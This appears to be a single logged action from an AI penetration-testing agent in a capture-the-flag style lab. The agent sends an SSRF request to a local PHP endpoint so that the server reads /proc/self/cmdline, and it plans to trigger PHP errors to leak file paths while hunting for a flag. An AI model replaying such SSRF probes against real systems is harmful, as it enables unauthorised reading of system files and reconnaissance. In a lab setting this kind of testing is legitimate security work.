# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 继续测试/proc/self/cmdline及触发PHP报错获取更多路径信息

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含进程命令行参数或flag路径线索","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/proc/self/cmdline","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"继续测试/proc/self/cmdline及触发PHP报错获取更多路径信息","identifier":"ssrf_proc_self_cmdline_test","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

